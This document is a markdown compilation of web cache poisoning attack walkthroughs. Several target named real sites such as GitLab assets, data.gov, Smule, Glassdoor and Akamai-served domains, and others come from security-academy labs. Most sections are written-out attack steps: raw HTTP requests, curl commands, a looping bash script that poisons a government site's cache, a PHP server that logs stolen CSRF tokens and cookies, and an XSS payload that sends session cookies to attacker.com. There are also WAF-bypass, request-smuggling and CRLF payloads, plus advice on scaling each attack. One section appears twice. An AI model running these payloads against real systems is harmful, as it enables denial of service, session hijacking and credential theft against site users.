 # Cache Poisoning:
Web cache poisoning is an advanced technique whereby an attacker exploits the behavior of a web server and cache so that a harmful HTTP response is served to other users.



# Cache Poisoning DoS:
This is an Authorization Header Cache Poisoning attack that causes a persistent Denial of Service (DoS) by poisoning Cloudflare's cache with 403 Forbidden responses.

## Step 1: Identify Cache Behavior
* Confirm Cloudflare is caching the target domain (sub.target.com).
* Identify cached file URLs (ZIP, DMG, TXT files).
* Verify Azure Storage backend is being used.

## Step 2: Find Unkeyed Header
* Test if `Authorization` header is NOT included in cache key.
* Send request with malformed `Authorization` header.
* Observe if 403 response gets cached by Cloudflare.

## Step 3: Craft Poisoning Request
```
GET /releases/hashes-exodus-21.2.12.txt?cachebuster=[RANDOM] HTTP/1.1
Host: sub.target.com
Authorization: SharedKeyLite myaccount:ctzMq410TV3wS7upTBcunJTDLEJwMAZuFPfr0mrrA08=
```

## Step 4: Trigger Cache Poisoning
* Send malicious request to target endpoint
* Receive 403 Forbidden response from Azure backend
* Cloudflare caches this 403 response

## Step 5: Verify Poisoning Success
* Send clean request (without Authorization header)
* Observe cached 403 response is served to normal users
* Confirm poisoning persists across different clients

## Step 6: Scale Attack
* Repeat for multiple file endpoints: exodus-linux-x64-21.4.9.zip, exodus-macos-21.3.29.dmg, Other downloadable files
* Time attack for when cache is about to expire

## Root Cause:
* Cloudflare doesn't include Authorization header in cache key
* Azure Storage rejects malformed SharedKey signatures with 403
* 403 response gets cached and served to all users

## Impact:
* Permanent DoS until cache expiration/purge
* Blocks all user downloads from sub.target.com
* Affects software updates and file access

# Cache Poisoning DoS via Method Override:
This is a HTTP Method Override Cache Poisoning attack that exploits GCP's acceptance of `x-http-method-override` header combined with Varnish cache misconfiguration to serve empty responses.

## Step 1: Reconnaissance
* Identify CDN domain: assets.gitlab-static.net
* Confirm Varnish caching via headers: X-Cache: HIT, X-Served-By: cache-*, Age header showing cache duration.

## Step 2: Identify Unkeyed Header
* Test if x-http-method-override header is NOT included in cache key.
* Verify GCP backend processes this header.
* Confirm Varnish ignores the header for cache key generation.

## Step 3: Test Method Override
```
GET /assets/webpack/[target-file.js]?cachebuster=[RANDOM] HTTP/1.1
Host: assets.gitlab-static.net
x-http-method-override: HEAD
```
* Observe empty response (typical HEAD request behavior).
* Confirm response gets cached by Varnish.

## Step 4: Verify Cache Poisoning
* Send normal GET request without the override header.
* Observe empty response is served from cache.
* Confirm poisoning affects all users requesting same URL.

## Step 5: Chain with PURGE Method
* Clear existing cache:
```
PURGE /assets/webpack/[critical-file.js] HTTP/1.1
Host: assets.gitlab-static.net
```
* Verify cache is cleared (response changes from HIT to MISS).
* Immediately poison the cleared cache with empty response.

## Step 6: Target Critical Assets
* Identify essential JS/CSS files used by GitLab UI: Main application bundles, Authentication flows, Dashboard components, Admin panel resources.
* Poison multiple critical files simultaneously.

## Root Cause Analysis:
* Varnish doesn't include x-http-method-override in cache key.
* GCP backend processes the override header and returns HEAD response.
* Empty response gets cached and served to GET requests.
* PURGE method is allowed without authentication.

## Attack Impact:
* Complete UI breakdown on GitLab.com.
* Broken functionality across all pages.
* Persistent until cache expiration or manual purge.
* Affects all users globally.

# Cache Poisoning to CSRF Token & Sensitive Data Leak
This is a X-Forwarded-Host Cache Poisoning attack that manipulates form actions and API endpoints to redirect sensitive data to attacker-controlled servers.

## Step 1: Identify Target Endpoint
* Target: https://www.smule.com/s/smule_groups/user_groups/user_name
* Confirm page contains forms and dynamic content
* Verify the page is cached (check Cache-Control, ETag headers)

## Step 2: Test Unkeyed Header
```
GET /s/smule_groups/user_groups/fossnow27 HTTP/1.1
Host: www.smule.com
X-Forwarded-Host: attacker.com
```
* Observe if response reflects attacker.com in: Form action attributes, API endpoints in JavaScript, Resource links (CSS, JS), Footer links.

## Step 3: Poison the Cache
* Send request with malicious X-Forwarded-Host header
* Confirm response modifications are cached
* Verify normal users receive poisoned content

## Step 4: Exploit CSRF Token Leakage
* Identify login/registration forms that submit to poisoned endpoints
* Form now submits to: https://attacker.com/user/check_email
* Capture CSRF tokens and sensitive data when users submit forms

## Step 5: Set Up Attacker Server
* Create PHP script that mimics Smule's API responses:
```
<?php
// Enable CORS to bypass same-origin policy
header('Access-Control-Allow-Origin: https://www.smule.com');
header('Access-Control-Allow-Credentials: true');
header('Content-Type: application/json');

// Log all received data
file_put_contents('stolen_data.txt', 
    "CSRF Token: " . $_SERVER['HTTP_X_CSRF_TOKEN'] . "\n" .
    "Email: " . $_POST['email'] . "\n" .
    "Cookies: " . $_SERVER['HTTP_COOKIE'] . "\n\n", 
    FILE_APPEND
);

// Return realistic response to avoid user suspicion
echo json_encode(["email" => true, "token" => "stolen_token"]);
?>
```
## Step 6: Chain Attacks
* CSRF Token Theft: Capture anti-CSRF tokens from poisoned forms
* Credential Harvesting: Redirect login forms to attacker server
* Session Hijacking: Capture session cookies via poisoned API calls
* Sensitive Data Exfiltration: Intercept user data submissions

## Root Cause Analysis:
* Varnish/CDN doesn't include X-Forwarded-Host in cache key 
* Backend application dynamically generates URLs based on this header
* Poisoned responses get cached and served to all users
* Form submissions leak data to attacker-controlled domains

## Impact Assessment:
* CSRF Token Disclosure → Account takeover
* Sensitive Data Leakage → Emails, personal information
* Credential Harvesting → Login credentials theft
* Session Hijacking → Account compromise
* Persistent Attack → Affects all users until cache purge

# Cache Poisoning DoS via CF-APP-INSTANCE Header
This is a CloudFoundry-specific cache poisoning attack that exploits the X-CF-APP-INSTANCE header to force 404 errors that get cached by CDNs, causing regional denial of service.

## Step 1: Identify Vulnerable Targets
* Identify CloudFoundry-based applications
* Confirm CDN presence (CloudFront, Cloudflare)
* Test targets: analytics.usa.gov, federation.data.gov, 18f.gsa.gov, code.gov

## Step 2: Test CF-APP-INSTANCE Header
```
GET /?cb=[CACHEBUSTER] HTTP/1.1
Host: federation.data.gov
X-CF-APP-INSTANCE: xxx:1
```
* Observe 404 response with cache-friendly headers
* Confirm error reveals internal hostname: cg-06ab120d-836f-49a2-bc22-9dfb1585c3c6.app.cloud.gov

## Step 3: Poison the Cache
* Use cache-buster parameters to avoid affecting real users
* Send multiple requests to ensure cache persistence
* Monitor CDN headers (X-Cache: Hit) to confirm poisoning

## Step 4: Automated Poisoning Script
```
#!/bin/bash
while true
do
    printf 'GET /?cb=xxx HTTP/1.1\r\n'\
'Host: federation.data.gov\r\n'\
'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:70.0) Gecko/20100101 Firefox/70.0\r\n'\
'Accept: */*\r\n'\
'Accept-Language: en-US,en;q=0.5\r\n'\
'Accept-Encoding: gzip, deflate\r\n'\
'X-CF-APP-INSTANCE: xxx:1\r\n'\
'Connection: close\r\n'\
'\r\n'\
    | openssl s_client -ign_eof -connect federation.data.gov:443
    sleep 1
done
```
## Step 5: Verify Cache Poisoning
* Test from clean environment (no cookies):
```
curl -i -s -k -X $'GET' \
    -H $'Host: federation.data.gov' \
    -H $'Accept-Encoding: gzip, deflate' \
    -H $'Connection: close' \
    $'https://federation.data.gov/?cb=xxx'
```
* Confirm 404 response is served from cache

## Step 6: Scale Attack Regionally
* Identify regional CDN endpoints using DNS checking tools
* Deploy poisoning scripts across multiple geographical locations
* Target specific regions by hitting regional CDN IPs directly

# Cache Poisoning DoS via CORS Misconfiguration
This is a CORS-based cache poisoning attack that exploits WordPress's wp-json API echoing the Origin header without proper cache keying, causing denial of service for cross-origin applications.

## Step 1: Identify Vulnerable Targets
* Find WordPress sites with wp-json API enabled
* Confirm CDN caching via X-Cache: hit headers
* Verify CORS implementation echoes Origin header

## Step 2: Test CORS Behavior
```
GET /wp-json/ HTTP/1.1
Host: en.instagram-brand.com
Origin: https://attacker.com
Observe Access-Control-Allow-Origin: https://attacker.com in response
```
* Confirm response is cached by CDN

## Step 3: Poison the Cache
* Use cache-buster parameters to avoid affecting production
* Send multiple requests from different origins to ensure wide poisoning
* Execute JavaScript from various HTTPS origins:
```
// Execute this 5-10 times from different origins
fetch('https://en.instagram-brand.com/wp-json/')
  .then(res => res.json())
  .then(json => console.log(json))
```
## Step 4: Verify Cache Poisoning
* Test from legitimate cross-origin frontend:
```
// From https://legitimate-frontend.com
fetch('https://en.instagram-brand.com/wp-json/')
  .then(res => res.json())
  .then(json => console.log(json))
  .catch(err => console.error('CORS Error:', err))
```
* Observe CORS error in browser console
* Confirm legitimate frontend can no longer access the API

## Step 5: Scale Attack
* Target multiple WordPress sites simultaneously
* Use automated scripts to poison from various origins
* Focus on headless WordPress deployments with separate frontend origins

## Root Cause Analysis:
* WordPress wp-json API echoes Origin header in Access-Control-Allow-Origin.
* CDN caches these responses without including Origin in cache key.
* Poisoned CORS headers break legitimate cross-origin requests.
* Affects headless/decoupled WordPress architectures.

## Attack Impact:
* Denial of service for headless WordPress applications.
* Breaks communication between frontend and WordPress backend.
* Affects all users relying on cross-origin API access.
* Persistent until cache expiration.
* Difficult to detect as API appears functional from same origin.

# Cache Poisoning to Stored DOM XSS
This is a sophisticated cache poisoning attack that chains X-Forwarded-Host header injection with DOM-based XSS to achieve persistent defacement and JavaScript execution.

## Step 1: Identify X-Forwarded-Host Reflection
* Test `X-Forwarded-Host header` reflection in HTML attributes:
```
GET /dataset/consumer-complaint-database?cachebuster=test HTTP/1.1
Host: catalog.data.gov
X-Forwarded-Host: attacker.com
```
* Observe reflection in data-site-root and data-locale-root attributes

## Step 2: Identify DOM XSS Sink
* Analyze JavaScript that uses these attributes:
```
// JavaScript fetches JSON from data-site-root value
var template_more = ['<tr class="toggle-show toggle-show-more">', 
  '<td colspan="' + cols + '">', 
  '<small>', 
  '<a href="#" class="show-more">' + this.i18n('show_more') + '</a>', 
  '<a href="#" class="show-less">' + this.i18n('show_less') + '</a>', 
  '</small>', 
  '</td>', 
  '</tr>'].join('\n');
  ```
* Identify this.i18n('show_more') loads from poisoned JSON

## Step 3: Set Up Malicious JSON Endpoint
* Host JSON file at attacker-controlled domain:
```
{
  "show_more": "Mostrar más <svg onload=alert(document.domain)>",
  "show_less": "Show Less"
}
```
## Step 4: Poison CloudFront Cache
```
curl -i -s -k -X $'GET' \
-H $'Host: catalog.data.gov' \
-H $'X-Forwarded-Host: portswigger-labs.net/catalog.data.gov_json_xss/json.php?' \
-H $'Connection: close' \
$'https://catalog.data.gov/dataset/consumer-complaint-database?dontpoisoneveryone=6'
```
## Step 5: Trigger DOM XSS
* Visit poisoned URL: https://catalog.data.gov/dataset/consumer-complaint-database?dontpoisoneveryone=6
* JavaScript fetches malicious JSON from poisoned data-site-root
* JSON payload injected into DOM without proper escaping
* XSS executes: alert(document.domain)

## Root Cause Analysis:
* Trusts X-Forwarded-Host - Header reflected in HTML attributes without validation
* Improper Cache Keying - CloudFront doesn't include header in cache key
* DOM XSS - JSON content injected into DOM without escaping
* Chain Vulnerability - Cache poisoning + DOM XSS = stored XSS

## Attack Impact:
* Persistent defacement of government website
* JavaScript execution in all visitors' browsers
* Session hijacking, credential theft, malware distribution
* Complete client-side compromise
* Affects all CloudFront edge locations

# Cache Deception Attack - User Information Disclosure
This is a Web Cache Deception attack that exploits path confusion to cache and expose authenticated user information to unauthenticated users.

## Step 1: Identify Cacheable Path Patterns
* Identify URL structures that might confuse the cache: /shop/trends/mens-dress-shoes/
* Look for directories that might be treated as file paths

## Step 2: Test Path Confusion
* Authenticated request:
```
GET /shop/trends/mens-dress-shoes/blahblah.css HTTP/1.1
Host: www.lyst.com
Cookie: session_id=USER_SESSION
```
* Observe if authenticated content gets cached

## Step 3: Verify Cache Poisoning
* Unauthenticated request (private browsing):
```
GET /shop/trends/mens-dress-shoes/blahblah.css HTTP/1.1
Host: www.lyst.com
```
* Check if cached response contains: User email address, Member ID, Personal information, Session data.

## Step 4: Extract Sensitive Information

* Analyze cached response for:
```
<!-- Look for user data in: -->
<script>
  userData = {email: "user@example.com", id: "12345"}
</script>
<meta>
```
* JSON data in JavaScript variables
* API responses with user details

## Step 5: Scale Attack
* Test multiple path patterns: `/shop/category/subcategory/fake.css`, `/user/profile/fake.js`, `/account/settings/fake.png`
* Identify which endpoints cache authenticated content.

## Root Cause Analysis:
* Path Confusion: Cache treats /path/fake.css as static file.
* Improper Cache Keying: Cache doesn't include authentication status.
* Dynamic Content Caching: User-specific content cached as static resource.
* CDN Misconfiguration: Cache rules don't account for authenticated responses.

## Attack Impact:
* User Information Disclosure: Email, member ID, personal data.
* Session Information Leakage: Authentication tokens, user identifiers.
* Account Takeover: Member IDs used for security features.
* Privacy Violation: Exposure of sensitive user information.

# Cache Poisoning to JavaScript Redirection Attack
This is a cache poisoning attack that exploits X-Forwarded-Host and X-Forwarded-Scheme headers to redirect JavaScript file requests to attacker-controlled domains, enabling stored XSS.

## Step 1: Identify Target Domain
* Identify JavaScript files imported by other Glassdoor domains
* Confirm CloudFront caching via Cf-Cache-Status headers

## Step 2: Test Unkeyed Headers
```
GET /test.js?cb=1 HTTP/2
Host: design.glassdoor.com
X-Forwarded-Host: youst.in
X-Forwarded-Scheme: http
```
* Observe redirect to http://youst.in/test.js
* Check Cf-Cache-Status: MISS on first request

## Step 3: Poison the Cache
* Send malicious request with cache-buster parameter
* Observe response contains redirect to attacker domain
* Confirm caching via `Cf-Cache-Status: HIT` on subsequent requests

## Step 4: Verify Cache Poisoning
* Visit poisoned URL in browser: https://design.glassdoor.com/test.js?cb=1
* Observe automatic redirect to http://youst.in/test.js
* Confirm poisoning affects all users

## Step 5: Target Production JavaScript Files
* Identify critical JS files used by Glassdoor websites:
```
// Common targets:
/main.js
/app.js
/widget.js
/analytics.js
/auth.js
```
* Poison these files to redirect to malicious domains

## Root Cause Analysis:
* Unkeyed Headers: CloudFront doesn't include X-Forwarded-Host and X-Forwarded-Scheme in cache key
* Header Trust: Backend application trusts these headers for URL generation
* Improper Redirect Caching: 30x responses with attacker URLs get cached
* Cross-Domain Impact: Other Glassdoor sites import JS from poisoned domain

## Attack Impact:
* Stored XSS: Control JavaScript execution on importing domains
* Session Hijacking: Steal authentication tokens and cookies
* Credential Theft: Capture login credentials through malicious JS
* Content Manipulation: Modify page content and functionality
* Malware Distribution: Serve malicious scripts to all users



# Account Takeover via Cache Poisoning XSS
This is a sophisticated cache poisoning attack that combines cookie reflection, WAF bypass, and cached XSS to achieve account takeover through session theft.

## Step 1: Identify Cookie Reflection
Target: https://www.abritel.fr/annonces/location-vacances/france_midi-pyrenees_46_stcere_dt0.php.js
* Discover hav cookie reflected in JavaScript response:
```
var hav="value from cookie"
```
## Step 2: Analyze WAF Protection
* Test payload: `xss"</script><svg/onload=alert(document.domain)>`
* Observe WAF blocks the attempt
* Identify WAF only escapes double quotes but allows < > characters

## Step 3: Develop WAF Bypass
* Break up blocked strings with double quotes:
```
Cookie: hav=xss"</sc"ript><sv"g/onloa"d=aler"t"(document.doma"in)>
```
* Server reflection becomes:
```
var hav="xss</script><svg/onload=alert(document.domain)>"
```
## Step 4: Exploit Cache Poisoning
* Send poisoned request to cacheable .js endpoint
* Confirm response is cached via cache headers
* Any user visiting the URL receives the XSS payload

## Step 5: Steal Session Token
* Discover window.INITIAL_STATE.system.cookie contains clear-text session
* Craft payload to exfiltrate session:
```
</script>
<script>
fetch('https://attacker.com/steal?session=' + btoa(window.INITIAL_STATE.system.cookie));
</script>
```
## Root Cause Analysis:
* Cookie Reflection: hav cookie value reflected without sanitization
* Incomplete WAF: Only escapes quotes, allows angle brackets
* Improper Caching: User-input reflected content cached as static JS
* Session Exposure: Clear-text session in JavaScript variable


# Cache Poisoning to Stored DOM XSS
This is a cache poisoning attack that chains X-Forwarded-Host header injection with DOM-based XSS to achieve persistent JavaScript execution on a government website.

## Step 1: Identify X-Forwarded-Host Reflection
* Test header reflection in HTML attributes:
```
GET /dataset/consumer-complaint-database?cachebuster=test HTTP/1.1
Host: catalog.data.gov
X-Forwarded-Host: attacker.com
```
* Observe reflection in data-site-root and data-locale-root attributes

## Step 2: Analyze DOM XSS Vector
* Identify JavaScript that uses reflected values:
```
var template_more = [
  '<tr class="toggle-show toggle-show-more">',
  '<td colspan="' + cols + '">',
  '<small>',
  '<a href="#" class="show-more">' + this.i18n('show_more') + '</a>',
  '<a href="#" class="show-less">' + this.i18n('show_less') + '</a>',
  '</small>',
  '</td>',
  '</tr>'
].join('\n');
```

## Step 3: Set Up Malicious JSON Endpoint
* Host JSON file at attacker domain:
```
{
  "show_more": "Mostrar más <svg onload=alert(document.domain)>",
  "show_less": "Show Less"
}
```
## Step 4: Poison CloudFront Cache
```
curl -i -s -k -X $'GET' \
-H $'Host: catalog.data.gov' \
-H $'X-Forwarded-Host: portswigger-labs.net/catalog.data.gov_json_xss/json.php?' \
-H $'Connection: close' \
$'https://catalog.data.gov/dataset/consumer-complaint-database?dontpoisoneveryone=6'
```
# Step 5: Trigger DOM XSS
* Visit poisoned URL in browser
* JavaScript fetches malicious JSON from poisoned data-site-root
* JSON payload injected into DOM without proper escaping
* XSS executes: `alert(document.domain)`

## Root Cause Analysis:
* Header Trust: Server trusts X-Forwarded-Host without validation
* Improper Cache Keying: CloudFront doesn't include header in cache key
* Unsafe DOM Injection: JSON content injected without escaping
* Chain Vulnerability: Cache poisoning + DOM XSS = stored XSS

## Attack Impact:
* Persistent defacement of government website
* JavaScript execution in all visitors' browsers
* Session hijacking and credential theft
* Complete client-side compromise
* Affects all CloudFront edge locations

# Web Cache Poisoning via Parameter Cloaking
Parameter cloaking cache poisoning, where a parameter is excluded from the cache key but still processed by the backend, allowing cache poisoning attacks.

## Step 1: Identify Excluded Parameter
* Target the home page and observe UTM parameters are supported
* Identify utm_content parameter is excluded from cache key
* Test cache behavior with different parameter combinations

## Step 2: Discover Parameter Cloaking
* Use semicolon to append parameters to utm_content:
```
GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=arbitraryFunction
```
* Observe the cache key only includes: /js/geolocate.js?callback=setCountryCookie
* But response contains: arbitraryFunction({"country" : "United Kingdom"})

## Step 3: Analyze Cache vs Backend Parsing
* Cache behavior: Treats utm_content=foo;callback=arbitraryFunction as single parameter
* Backend behavior: Parses semicolon-separated parameters within utm_content
* Inconsistency: Backend processes cloaked parameter, cache ignores it

## Step 4: Weaponize the Attack
* Target: /js/geolocate.js which is imported on every page
* Original function: setCountryCookie() processes geographic data
* Poison with XSS payload:
```
GET /js/geolocate.js?callback=setCountryCookie&utm_content=x;callback=alert(1)
```
## Step 5: Execute Cache Poisoning
```
GET /js/geolocate.js?callback=setCountryCookie&utm_content=x;callback=alert(1) HTTP/1.1
Host: vulnerable-website.com

HTTP/1.1 200 OK
X-Cache-Key: /js/geolocate.js?callback=setCountryCookie
X-Cache: HIT

alert(1)({"country" : "United Kingdom"})
```

## Step 6: Verify and Maintain Poisoning
* Resend request multiple times to ensure cache persistence
* Visit home page to confirm `alert(1)` executes
* Monitor for victim traffic to solve the lab

## Root Cause Analysis:
* Cache Key Mismatch: utm_content excluded from cache key
* Parameter Parsing Inconsistency: Backend processes semicolon-separated parameters
* JSONP Endpoint: callback parameter controls executed function
* Global Resource: /js/geolocate.js imported on all pages

## Attack Impact:
* Persistent XSS across entire application
* JavaScript execution in all users' browsers
* Complete client-side compromise
* Affects every page importing the poisoned resource

# Akamai Cache Poisoning via HTTP Request Smuggling
This is a critical HTTP request smuggling attack that affected all Akamai edge nodes globally, allowing cache poisoning across thousands of high-profile domains.

## Step 1: Discover HTTP Request Smuggling Vector
* Identify Akamai CDN infrastructure
* Test hop-by-hop header manipulation:
```
OPTIONS / HTTP/1.1
Host: target.com
Connection: Content-Length
Content-Length: [length of smuggled request]

GET /jacopotediosi_hackerone.js HTTP/1.1
Host: www.sky.com
```
## Step 2: Exploit Hop-by-Hop Headers
* Use Connection: Content-Length to mark Content-Length as hop-by-hop
* First Akamai proxy removes Content-Length header
* Second proxy processes body as separate request
* Causes request queue desynchronization

## Step 3: Verify Cache Poisoning
* Send smuggled request targeting different Akamai customer:
```
OPTIONS / HTTP/1.1
Host: demo.paypal.com
Connection: Content-Length
Content-Length: 45

GET /robots.txt HTTP/1.1
Host: www.sky.com
Observe response from www.sky.com cached under demo.paypal.com
```
## Step 4: Scale Attack Globally
* Use different geographical IPs to poison regional caches
* Target multiple high-profile domains simultaneously: PayPal, Airbnb, Starbucks, PlayStation, Hyatt Hotels, Valve Steam, Goldman Sachs
* Create arbitrary content on any Akamai-served domain

## Step 5: Weaponize for Maximum Impact
* Poison JavaScript files to achieve XSS:
```
OPTIONS /js/important.js HTTP/1.1
Host: vulnerable-site.com
Connection: Content-Length
Content-Length: 120

GET /malicious.js HTTP/1.1
Host: attacker-server.com
```
* Cache malicious scripts across entire Akamai network

## Root Cause Analysis:
* Hop-by-Hop Header Abuse: Connection: Content-Length marked Content-Length as transient
* Proxy Parsing Inconsistency: First proxy removed header, second proxy processed body as new request
* Request Queue Poisoning: Desynchronization caused responses to be served to wrong clients
* Global Cache Pollution: Poisoned responses cached across all edge nodes

## Attack Impact:
* Worldwide Cache Poisoning: Affected all Akamai edge nodes globally
* Arbitrary Content Injection: Create pages/files on any Akamai customer domain
* Cross-Domain Data Theft: Steal data from one domain and cache on another
* Persistent XSS: Poison JavaScript resources across entire CDN
* Mass Defacement: Modify content on thousands of high-traffic websites

# HTTP/2 Request Tunneling Cache Poisoning
HTTP/2 request tunneling to achieve cache poisoning when classic request smuggling is prevented by connection isolation.

## Step 1: Identify HTTP/2 Downgrade Vulnerability
* Set protocol to HTTP/2 in Burp Repeater
* Test header injection via :path pseudo-header:
```
:path /?cachebuster=1 HTTP/1.1\r\nFoo: bar
```
* Confirm normal response received, indicating injection capability

# Step 2: Establish Request Tunneling
* Change method to HEAD and craft malicious :path:
```
:path /?cachebuster=2 HTTP/1.1\r\n
Host: LAB-ID.web-security-academy.net\r\n
\r\n
GET /post?postId=1 HTTP/1.1\r\n
Foo: bar
```
* Verify tunneling works by receiving nested response

## Step 3: Identify XSS Reflection Point
* Discover /resources endpoint redirects to /resources/
* Test HTML reflection without encoding:
```
GET /resources?<script>alert(1)</script> HTTP/1.1
```
* Confirm payload reflects unencoded in response

## Step 4: Weaponize Tunneling for XSS
* Craft tunneling payload with XSS:
```
:path /?cachebuster=3 HTTP/1.1\r\n
Host: LAB-ID.web-security-academy.net\r\n
\r\n
GET /resources?<script>alert(1)</script> HTTP/1.1\r\n
Foo: bar
```
## Step 5: Bypass Content-Length Limitations
* Check normal GET / response Content-Length (e.g., 1500 bytes)
* Add padding to ensure tunnelled response exceeds main response:
```
GET /resources?<script>alert(1)</script>XXXXXXXXXXXXXXXX[PADDING] HTTP/1.1
```
* Pad until tunnelled response > main response Content-Length

## Step 6: Execute Cache Poisoning
* Remove cachebuster to poison production cache:
```
:path / HTTP/1.1\r\n
Host: LAB-ID.web-security-academy.net\r\n
\r\n
GET /resources?<script>alert(1)</script>XXXXXXXXXXXXXXXX[PADDING] HTTP/1.1\r\n
Foo: bar
```
* Resend every 5 seconds to maintain poisoned cache
* Wait for victim to trigger XSS

## Root Cause Analysis:
* HTTP/2 Downgrade: Frontend converts HTTP/2 to HTTP/1.1 improperly
* Path Pseudo-Header Injection: :path allows newline injection during downgrade
* Request Tunneling: HEAD method with injected request in body
* Content-Length Mismatch: Tunnelled response truncation exposes nested content

## Attack Impact:
* Persistent XSS via cache poisoning
* Bypasses connection isolation protections
* Affects all users visiting poisoned pages
* Difficult to detect during normal testing

# Chaining Cache Poisoning and CRLF Injection
This advanced attack combines cache key manipulation with CRLF injection to achieve persistent XSS through cache poisoning.

## Step 1: Identify Cache Behavior Patterns
* Observe redirect patterns: /login?lang=en → /login/?lang=en
* Note similar pattern in: /js/localize.js?lang=en&cors=0
* Send key requests to Burp Repeater for analysis:
GET / HTTP/2
GET /login?lang=en HTTP/2
GET /login/?lang=en HTTP/2
GET /js/localize.js?lang=en&cors=0 HTTP/2

## Step 2: Discover Unkeyed Parameters
* Use Param Miner to find parameters excluded from cache key
* Add header to reveal cache key: Pragma: x-get-cache-key
* Identify utm_content is unkeyed and reflected in responses

## Step 3: Test Injection Points
* Inject utm_content into `/login?lang=en` request
* Confirm parameter persists after removal (server-side processing)
* Focus on `/js/localize.js` endpoint with cors parameter

## Step 4: Exploit CORS Reflection
* Change `cors=0` to `cors=1` in JavaScript request
* Add `Origin: evil.com` header
* Observe origin reflection indicates permissive CORS

## Step 5: Craft CRLF Injection Payload
* Target: Overwrite `document.cookie='lang=en'` with `alert(document.cookie)`
* Create CRLF injection in Origin header: `Origin: evil.com%0d%0aContent-length:%2022%0d%0a%0d%0aalert(document.cookie)`

## Step 6: Chain Cache Key Manipulation
* Login Request:
```
GET /login?lang=en?utm_content=xyz%26cors=1$$origin=evil.com%250d%250aContent-length:%2022%250d%250a%250d%250aalert(document.cookie)$$%23
```
* JavaScript Request:
```
GET /js/localize.js?lang=en?utm_content=xyz&cors=1 HTTP/2
Origin: evil.com%0d%0aContent-length:%2022%0d%0a%0d%0aalert(document.cookie)$$$$
```

## Step 7: Execute Cache Poisoning
* Send both crafted requests repeatedly
* Monitor X-Cache: miss responses
* Visit home page to trigger `alert(document.cookie)`

## Root Cause Analysis:
* Cache Key Injection: Unkeyed utm_content parameter allows cache manipulation
* CRLF Injection: Unsanitized header values enable response splitting
* Double Encoding: %250d%250a → %0d%0a → CRLF interpretation
* Delimiter Alignment: $$ separators require precise payload positioning
* Fragment Termination: %23 (#) prevents parsing interference

## Attack Impact:
* Persistent XSS through cache poisoning
* Widespread malware delivery capability
* Cross-user session compromise
* Scalable attack affecting all cached content

